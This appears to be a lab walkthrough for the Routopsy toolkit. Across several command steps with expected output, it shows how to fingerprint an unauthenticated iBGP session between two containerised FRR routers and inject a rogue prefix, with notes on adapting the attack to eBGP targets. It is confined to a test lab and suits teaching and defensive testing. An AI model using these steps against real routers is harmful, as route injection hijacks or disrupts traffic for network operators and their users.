# BGP attack walkthrough

Fingerprint an unauthenticated BGP session and inject a prefix with Routopsy's
weaponised virtual router.

## Topology

```
          host bridge: clabbgp (10.20.20.254/24 on the host)
             │                    │
   clab-routopsybgp-r1     clab-routopsybgp-r2
   FRR, AS 65000           FRR, AS 65000
   eth1 = 10.20.20.1       eth1 = 10.20.20.2
   advertises             advertises
   203.0.113.0/24         198.51.100.0/24
             └────── iBGP, no TCP-MD5 ──────┘
                   Routopsy sniffs clabbgp from the host
```

r1 and r2 peer over unauthenticated iBGP, so a BGP OPEN crosses the segment and
Routopsy can read it. The host is on the segment via `clabbgp`, so the
weaponised router can establish its own session with a victim.

## 1. Deploy

```bash
cd playground/containerlab/bgp
./deploy.sh
```

Confirm the two routers are peered:

```bash
sudo docker exec clab-routopsybgp-r1 vtysh -c "show ip bgp summary"
# Neighbor     ... State/PfxRcd
# 10.20.20.2   ... 1            (Established)
```

## 2. Scan

```bash
cd ../../../routopsy-toolkit
sudo .venv/bin/python main.py --interface clabbgp --protocol bgp --scan --count 20
```

Expected (Routopsy reports the speaker, its ASN and router-id from the OPEN):

```
[-]Performing a scan on the following protocols: ['bgp']
[+]Detected an unauthenticated BGP speaker 10.20.20.1 (AS 65000, router-id 10.20.20.1)
```

> BGP OPENs are only sent when a session is (re)established. If the scan sees
> nothing, bounce a peer to force a fresh OPEN:
> `sudo docker exec clab-routopsybgp-r1 vtysh -c "clear ip bgp *"` then re-scan.

## 3. Attack — inject a route

```bash
sudo .venv/bin/python main.py --interface clabbgp --protocol bgp \
     --inject 6.6.6.0/24 --target 10.20.20.1
```

Routopsy stands up a BGP speaker in AS 65000 (the victim's observed ASN), peers
with r1, and advertises `6.6.6.0/24`.

## 4. Verify

The injected prefix propagates through r1 to r2:

```bash
sudo docker exec clab-routopsybgp-r1 vtysh -c "show ip bgp"
# *> 6.6.6.0/24   10.20.20.254   ...   (from the attacker)

sudo docker exec clab-routopsybgp-r2 vtysh -c "show ip bgp 6.6.6.0/24"
# shows 6.6.6.0/24 learned via the iBGP mesh
```

## 5. Clean up

```bash
sudo .venv/bin/python main.py --interface clabbgp --protocol bgp --clean --target 10.20.20.1
cd ../playground/containerlab/bgp && ./destroy.sh
```

## Notes

- This models the **internal-BGP** case (a compromised iBGP peer / route-
  reflector client): Routopsy defaults its local ASN to the victim's. For an
  eBGP target, edit `router bgp` in the generated `/tmp/config/<target>_bgpd.conf`
  to the ASN the victim expects from its peer.
- eBGP/iBGP both require the victim to accept the attacker as a neighbour — here
  the lab routers are configured to peer on the segment.
